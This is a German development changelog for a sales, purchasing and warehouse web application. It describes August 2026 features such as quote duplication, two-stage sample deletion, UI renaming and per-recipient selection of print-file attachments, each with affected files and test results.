- **Betroffene Dateien:** neu `frontend/src/components/sales/quote/form/{useQuoteForm.js,QuoteFormView.js,QuotePositionForm.js}`, `frontend/src/components/sales/quote/quoteTotals.js`, `backend/tests/test_sales_quote_direct_create.py`; geändert `backend/routes/sales.py`, `backend/routes/helpers/{inquiries.py,__init__.py}`, `backend/models/{sales.py,__init__.py}`, `frontend/src/components/sales/SalesQuotesPage.js`, `frontend/src/components/sales/quote/QuoteItemCard.js`, `frontend/src/components/sales/salesinquiry/InquiryPositionForm.js`, `frontend/src/components/purchase/inquiry/VariantsTable.js`, `CLAUDE.md`.
- **Verifikation:** `test_sales_quote_direct_create.py` **13 passed** — Nummern (ANG/PRJ), Detailseite lesbar (die zentrale Regression gegen fehlende `QuoteItem`-Pflichtfelder), Positionsfelder ohne Varianten mit VK ≠ EK, Varianten-Roundtrip inklusive Lieferzeit aus dem Stamm und Basis-Spiegelung, Klischee im Netto, zwei identische Positionen bleiben zwei, Artikel-Variante wird angelegt und beim zweiten Mal wiederverwendet, Liste + Projektakte, `check-conversions` ohne `inquiry_id`, Durchstich Freigabe → Bestellung (EK-basierter Wert, Split je Lieferant), 404/400. Zusätzlich der refaktorierte Konvertierungspfad VA → ANG mit 24 Einzelprüfungen gegengeprüft (alle Spezifikations-, Preis- und Alternativfelder, Projektnummer, `check-conversions`). Frontend: `npx craco build` „Compiled successfully", `eslint --config eslint.undefcheck.mjs` 0 Fehler.
- **Klickpfad im Browser vom Nutzer bestätigt** (2026-08-14).
- **Stolperstein:** Der Regressionslauf der **bestehenden** Suiten (`test_weitere_masse_fix.py` u. a.) hinterlässt Belege in der DB; 13 Belege vom 14.08. (AB, BEST, ANG, EA, VA) und 5 Artikel-Varianten am „Headerbeutel" wurden hinterher wieder entfernt, die Nummernkreise sind damit lückenlos. Zwölf der Altfehler in diesen Suiten sind vorbestehend (fest verdrahtete Kunden-/Beleg-IDs aus dem anderen Seed-Bestand, `variant_name` statt `variant_number`).

#### Nachtrag 2026-08-14: Menge und Staffelmenge waren doppelt
- **Rückmeldung des Nutzers:** „Wenn ich ein Angebot erstelle, kann ich Menge und Staffelmenge angeben, aber eigentlich sollte es entweder oder sein."
- **Ursache:** Der Preisblock hatte ein eigenes Feld „Menge (Stück)", obwohl `InquiryPositionForm` darüber schon die Staffelmengen rendert — deren erste Zeile in der Anfrage mit „Menge:" beschriftet ist und dort per `useSalesInquiries.handleSubmit` die `quantity` liefert. Zwei Eingabestellen für denselben Wert.
- **Fix:** Das separate Feld ist weg. `useQuoteForm.positionQuantity` leitet die Menge aus `staffed_prices[0]` ab; `applyTotals` schreibt sie bei jeder Änderung in die Position, damit Anzeige, Varianten-Erzeugung und Payload denselben Wert sehen. Der Preisblock zeigt sie nur noch an (rot „fehlt", solange keine da ist), neue Positionen bekommen eine leere Staffelzeile vorgegeben, und `handleSubmit` bricht mit Positionsnummer ab, wenn eine Menge fehlt.
- **Betroffene Dateien:** `frontend/src/components/sales/quote/form/{useQuoteForm.js,QuotePositionForm.js}`, `CLAUDE.md` (§5.1b).
- **Verifikation:** `npx craco build` „Compiled successfully", Undef-Check ohne Fehler. Der `ApprovalModal` sammelt die wählbaren Mengen über ein `Set` (`item.quantity` + Staffelmengen + Varianten) — die jetzt doppelte Basismenge erzeugt dort also keinen doppelten Eintrag.

### Angebot duplizieren – COMPLETED 2026-08-14
- **Wunsch:** „Ich würde gerne beim Verkauf/Angebot die Möglichkeit haben, das Angebot zu duplizieren mit Anpassungen. Also dann sollte die Nummer natürlich fortwährend weitergehen. Das ist für den Fall, wenn ein Kunde schon ein Angebot bekommen hat und diesmal das gleiche haben möchte, z. B. mit einer angepassten Menge. Aber auch andere Sachen sollen angepasst werden können. Und daraus sollte wie gewohnt auch eine AB erstellt werden können."
- **Zuschnitt (per Rückfrage bestätigt):** Anpassung im **vorbefüllten Formular** (nicht auf der Detailseite), **Kunde wechselbar**, **neue Projektnummer**.
- **Kein eigener Endpunkt.** Duplizieren ist dasselbe `POST /sales-quotes` wie die Direktanlage, nur mit vorbefülltem Formular: die Detailseite navigiert auf `/sales/quotes?duplicate=<id>`, `useQuoteForm.loadTemplateQuote` lädt das Angebot und mappt es über `positionFromQuoteItem`. Vorteil gegenüber einer serverseitigen Kopie: die Angebotsnummer wird erst beim Speichern gezogen — bricht man ab, entsteht weder ein halbfertiger Beleg noch eine Lücke im (zählenden) Nummernkreis. Und man bekommt die volle Erfassung inklusive Staffelmengen, Alternativen und Template-Feldern, die die Detailseite nur teilweise kann.
- **Was die Kopie bewusst nicht mitnimmt:** die Freigabe (`approved`, `selected_quantity` **und** die `selected_*`-Auswahlen aus dem `ApprovalModal`), Teillieferungen, Transportkalkulation, Laufzettel und die Anfrage-Verweise. Bei den `selected_*` war das eine bewusste Korrektur der ursprünglichen Absicht: eine mitgeschleppte alte Materialauswahl würde in `convert-to-purchase-order` (`sales.py:1318-1348`) still die im Formular geänderte Spezifikation überschreiben, und das Formular hat keine Oberfläche, um sie zu korrigieren. Die Kopie ist ein Entwurf und durchläuft die Freigabe von vorn.
- **Positions- und Varianten-IDs werden neu vergeben**, sonst trügen zwei Belege dieselben.
- **Kundenwechsel:** `adoptAttachmentsForCustomer` kopiert die Positionsanhänge über `POST /customer-files/{id}/copy` in die Ablage des Zielkunden — ohne das hingen sie zwar am Beleg, wären aber in dessen Drucksachen unsichtbar (dieselbe Falle wie beim Bestellimport in `useSalesInquiries.buildImportedAttachments`). Lieferadresse und Zahlungsbedingungen zieht der Endpunkt ohnehin über `backfill_customer_data` vom neuen Kunden.
- **Fallstrick Varianten-Regenerierung:** Der Debounce-Effekt im Hook baut die Varianten neu, sobald sich die Signatur einer Position ändert. Beim Vorbefüllen ist die Signatur unbekannt, der Effekt liefe also einmal los und ersetzte die geladenen Varianten samt EK/VK durch frisch generierte — bei quantity-only-Varianten mit anderem Ergebnis. `loadTemplateQuote` belegt deshalb `variantSigRef` **und** den Orphan-Cache vor dem ersten Effektlauf.
- **Klischee-Faktor beim Vorbefüllen:** `applyTotals` nimmt jetzt die Farbanzahl-Optionen als Parameter. Beim Laden ist der `productSettings`-State im selben Tick noch leer, die Anfangssumme hätte den Faktor sonst mit 1 gerechnet.
- **Betroffene Dateien:** `frontend/src/components/sales/quote/form/{useQuoteForm.js,QuoteFormView.js}`, `frontend/src/components/sales/{SalesQuotesPage.js,SalesQuoteDetailPage.js}`, `backend/models/sales.py` (`copied_from_quote_id/-number` in `SalesQuote` und `SalesQuoteCreate`), `backend/routes/sales.py`, `backend/tests/test_sales_quote_direct_create.py`, `CLAUDE.md` (§5.1b).
- **Verifikation:** Suite auf **15 passed** erweitert (Kopie bekommt eigene Nummern und Verweis, Original bleibt unverändert, toter Verweis bricht das Anlegen nicht). Zusätzlich ein API-Durchstich, der das Frontend-Mapping nachbildet: Original mit Varianten + Einzelposition → zurückgelesen → Menge verdoppelt → Kopie auf einen **anderen** Kunden → 17 Einzelprüfungen grün (eigene Nummern, Verweis, Kundenwechsel samt Adresse, Varianten mit neuen IDs, VK/EK aus der Basis-Variante gespiegelt, Klischee und Template-Werte erhalten, Original unangetastet) → daraus **AB erzeugt**, die Menge und Projektnummer der Kopie übernimmt. Frontend: `npx craco build` „Compiled successfully", Undef-Check ohne Fehler.
- **Klickpfad im Browser vom Nutzer bestätigt** (2026-08-14).

### Muster: Löschen wird zweistufig, Filter nach Bestellung – COMPLETED 2026-08-14
- **Wunsch:** „Wenn ich auf ‚löschen' klicke, dann soll es als ‚Aufgebraucht' gelten. Wenn ich beim ‚Aufgebrauch' noch mal auf ‚löschen' klicke, dann soll es erst wirklich gelöscht werden. Außerdem möchte ich bei den Mustern auch nach Bestellungen filtern können."
- **„Aufgebraucht" gab es schon** — die Musterseite kennt den Zustand als Badge und meint damit schlicht `quantity == 0` (`SamplesPage.js`, Badge neben „Auf Lager"). Der Wunsch passt damit ohne neues Statusfeld auf das bestehende Modell: `DELETE /samples/{id}` bucht bei Bestand > 0 nur den Rest aus (Bewegung `out`, Notiz „Als aufgebraucht markiert") und löscht erst beim Aufruf auf einem aufgebrauchten Muster endgültig.
- **Rechte (per Rückfrage):** Aufbrauchen darf **jeder Mitarbeiter** — dieselbe Person kann den Bestand über „Buchen → Entnahme" ohnehin auf 0 bringen, und der Schritt ist über eine Zubuchung umkehrbar. Das endgültige Löschen bleibt **Admins** vorbehalten; der Papierkorb erscheint bei aufgebrauchten Mustern deshalb nur für sie. Die Tabelle zeigt in der ersten Stufe ein `PackageX`-Symbol (wie das Badge), erst in der zweiten den Papierkorb.
- **Fallstrick, der fast Datenreste hinterlassen hätte:** Die Aufräum-Fixtures in `test_samples.py` und `test_sample_from_packing_item.py` löschten Muster mit **einem** DELETE. Mit der neuen Semantik hätte das nur ausgebucht und die Einträge in der DB gelassen. Beide Fixtures löschen jetzt zweimal.
- **Filter nach Bestellung:** Die Bestellnummer stand nur an den Bewegungen (`source_order_number`); ein Muster kann über mehrere Wareneingänge zusammenwachsen. Der Musterartikel führt sie deshalb zusätzlich als Liste `source_order_numbers` mit (`book_sample_in`, `$addToSet`), damit die Filterung wie alle anderen clientseitig laufen kann. `SampleFilterBar` bekam dafür das Flag `multi` — bei Listenfeldern gilt „enthält" statt Gleichheit —, und die Freitextsuche findet Bestellnummern mit. Ein Muster aus zwei Bestellungen erscheint bei beiden Filterwerten, mit vollem Bestand: es ist ein physischer Stapel, anteilig ginge nicht.
- **Migration** `backend/scripts/migrate_sample_source_orders.py` zieht die Nummern für vorhandene Muster aus den Bewegungen nach (idempotent, `--dry-run`).
- **Betroffene Dateien:** `backend/routes/samples.py`, `backend/models/sample.py`, `backend/services/sample_service.py`, neu `backend/scripts/migrate_sample_source_orders.py`, `frontend/src/components/SamplesPage.js`, `frontend/src/components/samples/{SampleFilterBar.jsx,SampleTable.jsx,useSamples.js}`, `backend/tests/{test_samples.py,test_sample_from_packing_item.py}`, `CLAUDE.md` (§5.5b).
- **Verifikation:** `test_samples.py` + `test_sample_from_packing_item.py` **30 passed**, darunter vier neue Fälle (erste Stufe bucht aus und protokolliert die Bewegung, zweite Stufe löscht samt Historie, Aufbrauchen ist per Zubuchung umkehrbar, Bestellnummer landet ohne Doppeleintrag am Muster). Migration im Container: Probelauf, echter Lauf (2 Muster ergänzt, eines aus 3 Bestellungen, eines aus 2) und zweiter Lauf mit „nichts zu tun". Frontend: `npx craco build` „Compiled successfully", Undef-Check ohne Fehler.
- **Nicht verifiziert:** der Klickpfad im Browser.

#### Nachtrag 2026-08-14: Muster aus der Packliste wird zum Auftrag
- **Wunsch:** „Wenn aus dem Wareneingang der Muster genommen wurde, da bitte aus der Packlist den Button ausblenden. Wenn es dann der Packliste gesagt wird: Muster entnehmen, dann soll die Menge nicht runtergehen sondern als Auftrag/Hinweis für Lager/Verpackung stehen … dann am besten mit einem Button bestätigen, dass es gemacht wurde, und dann erst die Zahl reduzieren."
- **Warum das richtig ist:** Bisher zog `/samples/from-packing-item` sofort von `quantity_production` ab. Die Ware liegt zu dem Zeitpunkt aber noch im Stapel — auf dem Papier war sie weg, physisch noch da. Jetzt hinterlegt der Aufruf nur einen Auftrag (`sample_request` am Packing-Item), und `POST /samples/packing-request/{id}/confirm` erledigt beides gemeinsam: Musterbuchung **und** Mengenabzug. Damit ist die Menge nie doppelt gezählt. `DELETE /samples/packing-request/{id}` verwirft einen offenen Auftrag.
- **Zuschnitt (per Rückfrage):** Der Auftrag ist in **Lager → Verpackung** sichtbar und wird dort bestätigt (nicht in der Packliste, nicht im Warenausgang). Der Musterbestand entsteht **erst beim Bestätigen**. Statt des ausgeblendeten Buttons steht in der Packliste ein Hinweis, wenn im Wareneingang schon Muster entnommen wurden.
- **Bewusst ohne Statusprüfung beim Bestätigen:** Beauftragt wird in der Packliste (`offen`), erledigt wird in der Verpackung (`in_verpackung`) — eine Statusbedingung würde genau den vorgesehenen Weg blockieren.
- **`incoming_sample_quantity`** kommt neu aus `logistics_service.enrich_packing_items_with_shipping_info`: Die Wareneingangs-Mustermenge steht nur auf der Bestellposition (`sample_quantity`), die Packliste braucht sie zum Ausblenden. Ein Batch-Query je Bestellung statt einer Auflösung pro Position. Das Backend lehnt die Beauftragung in dem Fall zusätzlich ab.
- **Ein offener Auftrag je Position:** Ein zweiter Aufruf korrigiert die Menge, statt einen zweiten Auftrag anzulegen. In der Packliste wird der Button dann zum Badge „Muster beauftragt: 200 Stk." mit „ändern"/„verwerfen".
- **Betroffene Dateien:** `backend/routes/samples.py`, `backend/models/logistics.py` (`sample_request`), `backend/services/logistics_service.py`, `frontend/src/components/logistics/PacklistTab.js`, `frontend/src/components/warehouse/{VerpackungTab.js,SampleBookingModal.jsx}`, `backend/tests/test_sample_from_packing_item.py`, `CLAUDE.md` (§5.5b).
- **Verifikation:** `test_sample_from_packing_item.py` + `test_samples.py` **38 passed**. Die bestehenden Buchungstests laufen über einen Helfer weiter, der beide Stufen nacheinander ausführt; neu sind acht Fälle (Auftrag rührt die Menge nicht an und erzeugt keinen Musterbestand, Bestätigen bucht und zieht ab, zweiter Auftrag ersetzt den ersten, Verwerfen, Bestätigen ohne Auftrag → 400, Beauftragung gesperrt nach Wareneingangs-Muster, `incoming_sample_quantity` mit und ohne Wareneingangs-Muster). Dafür gibt es eine zweite Fixture, die das Muster **vor** dem Versand an die Logistik bucht — danach lehnt `/samples/from-incoming` ab. Angrenzend `test_split_off.py`, `test_lager_pick.py`, `test_internal_warehouse.py` **47 passed**. Frontend: `npx craco build` „Compiled successfully", Undef-Check 0 Fehler.
- **Nicht verifiziert:** der Klickpfad im Browser.

### Wording-Anpassung: fünf Begriffe im UI und auf den Belegen – COMPLETED 2026-08-15
- **Problem:** Die Benennung im UI wich vom Sprachgebrauch im Betrieb ab. Fünf Begriffe wurden umbenannt — ausschließlich sichtbarer Text (Labels, Buttons, Toasts, Fehlermeldungen, PDF- und E-Mail-Texte). Datenmodell, Status-Werte, Routen, Komponenten-/Dateinamen und `data-testid` blieben unverändert.
- **Umbenennungen:** Drucksachen → **Druckdaten** (Kunden-Tab) · Packliste → **Pickliste** · Verpackung → **Kommissionierung** · Variante → **Artikel** · Klischeekosten → **Klischeekosten pro Farbe**.
- **Drucksachen zweigeteilt:** Der Kunden-Tab heißt „Druckdaten". In den Unternehmenseinstellungen meinte „Drucksachen" dagegen die gedruckten Belege — dort steht jetzt **„Belege"**, weil „Druckdaten" sachlich falsch wäre.
- **Verpackung nur als Substantiv.** Verbformen bleiben bewusst stehen: Status „Wird verpackt", Spalte „Verpackt/Prod.", Badge „JETZT VERPACKEN", „Stk. verpackt" — sonst hätte man den Statusraum sprachlich zerfasert, ohne dass der DB-Wert `in_verpackung` mitgeht. Ebenso bleibt „Verpackungstyp" (Packmittel, kein Arbeitsschritt). Einzige Ausnahme: der Warenausgangs-Status `packed` heißt jetzt **„Kommissioniert"** — eigener Statusraum, gespiegelt in `warehouse.py::OUTGOING_STATUS_LABELS` und `WarenAusgangTab.js::STATUS_CONFIG`.
- **Variante → Artikel kollidierte mit dem vorhandenen „Artikel".** Die Umbenennung der Stammdaten-Ebene war schon früher passiert (`articles` = „Produkte", Varianten = „Artikel"); übrig waren Lagerbestand, Lieferschein (+PDF), Lieferanten-Mail, Musterlager-Suche, Schnellbestellung und die PDF-Spaltenkopf-Map. Dort stand „Artikel" (Produktname) direkt neben „Variante" (7-stellige Nummer). Auflösung: **Produktname → „Produkt", Variante → „Artikel"**. Ein flächendeckendes „Artikel → Produkt" über die ganze App war ausdrücklich **nicht** Teil der Änderung — nur die Kollisionsansichten.
- **Klischee bis auf die Belege.** Vier Backend-Stellen tragen denselben Text „Klischeekosten pro Farbe zu <Produkt>": `pdf_service._get_cliche_label` (Angebot/Bestellung/AB), das hartcodierte zweite PDF-Layout, das Rechnungs-PDF und `utils/pricing.document_lines`. Die letzten beiden **müssen wortgleich bleiben**, sonst weicht die eingebettete ZUGFeRD-XML vom sichtbaren PDF ab (derselbe Fehler wie 2026-08-12). In der Rechnungszeile ist der ausgewiesene Betrag weiterhin der Gesamtbetrag mit Suffix „(Faktor N)"; „pro Farbe" beschreibt dort die Basis, nicht den Betrag — bewusst so, damit alle Belegarten denselben Wortlaut tragen.
- **Persistierte Altdaten bleiben:** Audit-Notizen in `warehouse_notes` wurden nicht migriert; bereits geschriebene Zeilen tragen weiter „Packliste"/„Verpackung". Neue Zeilen schreiben die neuen Begriffe.
- **Code-Kommentare und Docstrings wurden nicht angefasst** — nur `CLAUDE.md`/`AGENTS.md` sind nachgezogen, dort mit einer neuen Vokabeltabelle „UI ↔ Code" in §11.
- **Betroffene Dateien:** Frontend `CustomerDetailPage.js`, `CompanySettingsPage.js`, `StockPage.js`, `LogistikPage.js`, `customer-detail/documents/DocumentsHistorySection.jsx`, `shared/{AttachmentUploader.jsx,ClicheCostsDisplay.jsx}`, `logistics/{PacklistTab.js,StockTab.js,SplitOffModal.jsx,ScheduledSendModal.js,LagerPickModal.jsx,DeliveryNoteTab.js,freight/FreightFormModal.jsx}`, `warehouse/{WarenEingangTab.js,VerpackungTab.js,WarenAusgangTab.js}`, `purchase/QuickPurchaseOrderModal.jsx`, `samples/SampleFilterBar.jsx`, `accounting/IncomingInvoicesTab.js`, `sales/salesinquiry/QuotePreCheckModal.js`, `settings/{BusinessRulesPage.js,ProductTemplatesPage.js,DatabaseSettingsPage.js,EmployeesPage.js,product-settings/PropertySection.js}` · Backend `routes/{logistics.py,samples.py,warehouse.py,purchase.py}`, `services/{pdf_service.py,email_service.py,logistics_service.py,customer_analytics.py,templates/packing_list.py}`, `utils/pricing.py` · Tests `test_return_to_packlist.py`, `test_zugferd.py` · `CLAUDE.md`, `AGENTS.md`.
- **Verifikation:** Frontend `npx craco build` „Compiled successfully", Undef-Check 0 Fehler. Gegenprobe per grep, dass `in_verpackung`, `for_packlist`, `packing_items`, `variant_number`, `cliche_costs` und alle `data-testid` unverändert sind. Backend **128 passed, 2 skipped**: `test_zugferd.py` + `test_cliche_multiplier.py` (27), `test_return_to_packlist.py` (6 — prüft die neuen Audit-Texte „Zurück in Pickliste"/„Kommissionierung" und belegt damit zugleich, dass der Container den neuen Code fährt), `test_incoming_invoice_cliche.py` + `test_cliche_multiplier_api.py` + `test_split_off.py` + `test_lager_pick.py` (51), `test_packing_warehouse_flow.py` + `test_scheduled_send.py` + `test_internal_warehouse.py` + `test_sample_from_packing_item.py` (44).
- **Im Browser bestätigt (2026-08-16):** die neuen Bezeichnungen im UI und die Positionszeile „Klischeekosten pro Farbe zu &lt;Produkt&gt;" im gerenderten PDF. Die eingebettete ZUGFeRD-XML trägt denselben Text über `utils/pricing.document_lines`, abgesichert durch die Assertion in `test_zugferd.py` — sie wurde nicht zusätzlich von Hand geöffnet.

### Eingangsrechnung: Artikelnummer und Bestellnummer in der Positionstabelle – COMPLETED 2026-08-15
- **Problem:** In Buchhaltung → Eingangsrechnungen zeigte die Positionstabelle nur Produktname, Menge, Preis/1000, Klischee und Gesamt. Zu welchem Artikel und zu welcher Bestellung eine Position gehört, war beim Prüfen der Lieferantenrechnung nicht ablesbar — bei mehreren zugeordneten Bestellungen ließ sich eine Position gar nicht mehr zuordnen.
- **Ursache für die fehlende Bestellnummer:** `prefill-from-orders` lieferte `order_number` bereits mit, aber `PUT /incoming-invoices/{id}/positions` baut die Positionen feldweise neu auf und verwarf jedes nicht ausdrücklich übernommene Feld. Die Nummer war also nach dem ersten Speichern weg. `variant_number` fehlte zusätzlich schon im Prefill.
- **Fix Backend (`routes/invoices.py`):** `prefill_positions_from_orders` gibt `variant_number` aus der Bestellposition mit; `save_incoming_invoice_positions` reicht `variant_number` und `order_number` durch.
- **Fix Frontend (`accounting/IncomingInvoicesTab.js`):** Je eine Spalte **Artikel** (`variant_number`) und **Bestellung** (`order_number`) im Positions-Editor und in der gespeicherten Ansicht, beide frei editierbar — manuell erfasste Positionen ohne Bestellbezug lassen sich so ebenfalls beschriften. Die bisherige Spalte „Artikel" heißt jetzt **„Produkt"**, sonst stünden zwei gleichnamige Spalten nebeneinander (dieselbe Auflösung wie im Lagerbestand, §11 Vokabular).
- **Altdaten heilen sich:** Bestehende Positionen tragen kein `order_number`, wohl aber `matched_order_id`. `orderNumberFor` löst die Nummer über `purchase_order_refs` der Rechnung auf; `startEditPositions` zieht den Fallback in den Formular-State, damit er beim nächsten Speichern am Datensatz landet. Keine Migration nötig.
- **Layout:** Die Positionszeile trägt jetzt neun Felder — Header und Zeile teilen sich `POSITION_GRID` mit 16 statt der Tailwind-Standard-12 Spalten (arbitrary value, keine Config-Änderung). Der `colSpan` der Summenzeile wurde von 4/5 auf 6/7 nachgezogen.
- **Betroffene Dateien:** `backend/routes/invoices.py`, `frontend/src/components/accounting/IncomingInvoicesTab.js`, `backend/tests/test_incoming_invoice_cliche.py`.
- **Verifikation:** `test_incoming_invoice_cliche.py` **7 passed**, davon zwei neue (Prefill liefert beide Nummern; beide überleben den Speicher-Roundtrip — genau der Fall, der vorher brach). Frontend `npx craco build` „Compiled successfully", Undef-Check 0 Fehler; die arbitrary Grid-Klasse ist im gebauten CSS enthalten. Manueller API-Roundtrip mit einer Wegwerf-Rechnung bestätigt, dass beide Felder gespeichert und wieder ausgeliefert werden; Prefill gegen echte Bestellungen liefert 7-stellige Artikelnummern und `BEST-…`-Nummern.
- **Im Browser bestätigt (2026-08-16):** die Positionstabelle mit beiden neuen Spalten.

### Druckdaten beim E-Mail-Versand einzeln auswählbar – COMPLETED 2026-08-15
- **Problem:** Beim Mailversand ließ sich nicht steuern, welche Druckdaten mitgehen. Die Einkaufsanfrage hatte nur eine Checkbox „Anhänge mitsenden (N Dateien)" — alles oder nichts. Bei mehreren Lieferanten bekam jeder die Druckdaten *aller* Positionen, auch die fremder Lieferanten. Angebot, AB und Bestellung hängten überhaupt keine Druckdaten an, nannten sie aber im Mailtext.
- **Auswahlliste:** `GET /api/print-files/{document_type}/{document_id}` (`routes/customer_files.py` → `helpers/attachments.collect_print_files`). Ein Eintrag je Datei, dedupliziert über `file_id`, mit allen Fundstellen (`positions[]`) und Lieferanten (`supplier_ids[]`).
- **Vorbeleg-Kette:** `PRINT_FILE_SOURCES` läuft die Eltern transitiv ab — eine AB erreicht darüber Bestellung → Angebot → Einkaufsanfrage → Verkaufsanfrage (verifiziert: fünf Ebenen an AB-2026-00142). Zyklusschutz über `visited` + `MAX_PRINT_FILE_DEPTH`, weil vereinzelt Belege auf sich selbst zurückverweisen. Ohne die Kette fehlten genau die Dateien, die am Anfang hochgeladen und nie an den Folgebeleg kopiert werden.
- **Versand:** Alle vier Endpunkte nehmen `selected_file_ids`; `resolve_selected_print_files` macht daraus Anhänge. Leere oder fehlende Auswahl ⇒ keine Druckdaten. **Ausnahme Einkaufsanfrage:** fehlt der Schlüssel ganz, greift weiter `include_attachments` — daran hängen ältere Aufrufer und `test_email_modal.py`. Eine *leere Liste* heißt dort ausdrücklich „nichts".
- **Vorauswahl bewusst ungleich:** EA alles an (unverändertes Verhalten), Angebot/AB/Bestellung alles aus. Sonst hätte der erste Versand nach dem Update ungefragt Kundendateien an Kunden und Lieferanten geschickt, die vorher nie mitgingen.
- **Je Empfänger:** Die EA geht an mehrere Lieferanten, die Auswahl liegt deshalb als `{ email: [file_id] }` im Modal. `splitFilesBySupplier` filtert vor: Dateien mit `supplier_id` nur beim eigenen Lieferanten, Dateien **ohne** Zuordnung bei jedem — abgesetzt dargestellt, weil die Lieferantenzuordnung an den Positionen lückenhaft ist (im Bestand 5 von 9 Positionen). Eine Vorfilterung, die das ignoriert, hätte Dateien stillschweigend unterschlagen.
- **Korrektur einer Fehlannahme:** `filter_supplier_id` filtert **nur die RPT-Infos**, nicht die Positionsliste — die Positionsauswahl (`selected_item_ids`) gilt global für alle Empfänger. Die Lieferantenzuordnung der Druckdaten musste deshalb neu aus `item.supplier_id` (mit Fallback auf die Varianten) gewonnen werden.
- **Mailtext folgt der Auswahl:** Die Zeile „Anhänge: …" zeigt nur noch, was tatsächlich anhängt. Versand und Text teilen sich `utils/attachments.filter_attachments_by_file_ids` — die Funktion liegt in `utils/`, nicht in `routes/helpers/`, weil `services/email_service` sie braucht und `services/` nicht auf `routes/` zeigen darf.
- **Rechnung bleibt außen vor:** Ihr Positionsmodell kennt keine `attachments`; dort gibt es weiterhin nur PDF, globale Anlagen und Einmal-Anhang.
- **Bekannte Lücke:** Die EA-Vorschau (`positions_html`) rendert gar keine Anhänge-Zeile, deshalb schickt das Frontend dorthin keine `selected_file_ids`. Der Backend-Parameter ist vorhanden (`visible_file_ids`), greift aber nur im vollständigen `html`.
- **Betroffene Dateien:** `backend/routes/helpers/attachments.py` (+`__init__.py`), `backend/utils/attachments.py`, `backend/routes/{customer_files.py,purchase.py,sales.py}`, `backend/services/email_service.py`, `frontend/src/components/shared/{usePrintFiles.js,PrintDataSelector.jsx}`, `frontend/src/components/purchase/{PurchaseOrderDetailPage.js,inquiry/PurchaseInquiryEmailModal.js,purchase-order-detail/EmailModal.js}`, `frontend/src/components/sales/quote/EmailModal.js`, `backend/tests/test_print_file_selection.py`, `CLAUDE.md` (§5.9).
- **Verifikation:** `test_print_file_selection.py` **14 passed** (Filterlogik als Unit-Test, Endpunkt je Belegart, Dedupe, Vorbeleg-Kette, 400/404). `test_attachment_helpers.py` + `test_customer_files.py` + `test_purchase_inquiry_email_preview.py` **53 passed**. Frontend `npx craco build` „Compiled successfully", Undef-Check 0 Fehler. Direktprüfung gegen die DB: Auswahl `None`/`[]`/eine/alle/unbekannt ergibt 0/0/1/alle/0 Anhänge.
- **Im Browser bestätigt (2026-08-16):** echter Mailversand aus allen drei Dialogen — Einkaufsanfrage, Bestellung und Angebot; die ausgewählten Druckdaten kommen als Anhang an. Automatisiert wird `send-email` weiterhin **nicht** aufgerufen, weil Resend mit gültigem Key echte Mails verschickt.
- **Vorbestehend rot:** `test_email_preview_fix.py` (5×) hängt an einer fest verdrahteten Anfrage-ID, die in dieser DB nicht existiert — unabhängig von dieser Änderung.

### Druckdaten-Auswahl: freie E-Mail-Adresse zeigte keine Dateien – FIX 2026-08-15
- **Problem:** Wurde im Versand-Dialog eine Adresse von Hand eingetippt (statt einen Lieferanten zu wählen), war die Druckdaten-Liste leer. Auswählen war damit unmöglich — gemeldet direkt nach der Einführung der Auswahl.
- **Ursache:** `splitFilesBySupplier` (`frontend/src/components/shared/usePrintFiles.js`) sortierte Dateien in `own` nur bei `supplierId && ids.includes(supplierId)`. Ohne `supplierId` fiel jede Datei mit Lieferantenzuordnung durch **beide** Zweige und verschwand. Nur Dateien ganz ohne Zuordnung blieben übrig — und die sind im Bestand die Ausnahme. Der Docstring der Funktion beschrieb bereits das richtige Verhalten („dann trifft der Absender die Auswahl komplett selbst"), der Code setzte es nie um.
- **Fix:** Ohne `supplierId` landen alle Dateien in `own` und sind damit sichtbar und vorausgewählt. Eine Filterung ist dort sinnlos: Das System weiß nicht, wem die Adresse gehört, und würde nur stillschweigend unterschlagen.
- **Transparenz statt Filter:** Weil an eine unbekannte Adresse damit auch fremde Druckdaten gehen können, gruppiert `PrintDataSelector.buildGroups` in diesem Fall nach Lieferant („Zugeordnet zu Meier GmbH"), gespeist aus dem neuen `supplierNamesOf` (Namen aus `positions[].supplier_name`). Bei bekanntem Lieferanten bleibt die Darstellung wie zuvor: seine Dateien oben, nicht zugeordnete darunter.
- **Betroffene Dateien:** `frontend/src/components/shared/{usePrintFiles.js,PrintDataSelector.jsx}`, `CLAUDE.md` (§5.9).
- **Verifikation:** Filterlogik gegen drei Empfängerarten geprüft — Lieferant S1 sieht 2 (eigene + nicht zugeordnete), S2 sieht 2, freie Adresse sieht alle 3 und hat alle vorausgewählt. `npx craco build` „Compiled successfully", Undef-Check 0 Fehler. Frontend-Tests gibt es im Repo nicht; die Prüfung lief über ein Skript gegen die echte Funktion.

### Druckdaten-Auswahl: immer alle Dateien sichtbar, mehrere Postfächer je Lieferant – 2026-08-15
- **Problem (aus der Praxis gemeldet):** Die Vorfilterung nach Lieferant schränkte nicht nur die Vorauswahl ein, sondern die **Sichtbarkeit**. Wer die Anfrage an einen anderen Lieferanten schickte, sah dessen fremde Druckdaten gar nicht und konnte sie folglich nicht mitschicken — obwohl das im Alltag vorkommt (Nachproduktion, zweiter Lieferant). Dazu: ein Lieferant hat mehrere Postfächer, im Dialog stand aber nur `email_inquiries` zur Wahl.
- **Fix Sichtbarkeit:** `splitFilesBySupplier` → `groupFilesBySupplier` mit drei Töpfen (`own`, `unassigned`, `foreign`). **Alle** werden gerendert; die Zuordnung steuert nur noch Gruppenüberschriften und die Vorauswahl (`preselectedFileIds` = `own` + `unassigned`). Fremde Dateien sind sichtbar, aber ungehakt — zuwählen ist eine bewusste Handlung, damit beim schnellen Durchklicken nichts Fremdes mitgeht.
- **Fix Adressen:** `supplierEmailOptions` sammelt `email_inquiries`, `email_orders`, `email_print_data` und alle `contacts[].email`. Das Dropdown gruppiert sie per `<optgroup>` je Lieferant, der Wert ist `"<supplierId>|<email>"`; `addSupplierEmail(supplier, email)` nimmt die Adresse entgegen. Damit behält **jede** Adresse die Lieferantenzuordnung — vorher verlor jede zusätzliche (getippte) Adresse sie und bekam deshalb die falsche Vorauswahl. Die Empfänger-Chips zeigen jetzt Lieferant **und** Adresse, sonst wären zwei Postfächer desselben Lieferanten nicht unterscheidbar.
- **Bemerkenswert:** `email_print_data` heißt im Lieferantenstamm „Mail für Druckdatenbearbeitung" — genau das Postfach, an das die Druckdaten gehören. Es war bis dahin im Versand-Dialog nicht erreichbar.
- **Versand unverändert:** Die Mails gehen weiter gleichzeitig raus (`Promise.allSettled`), nicht sequentiell.
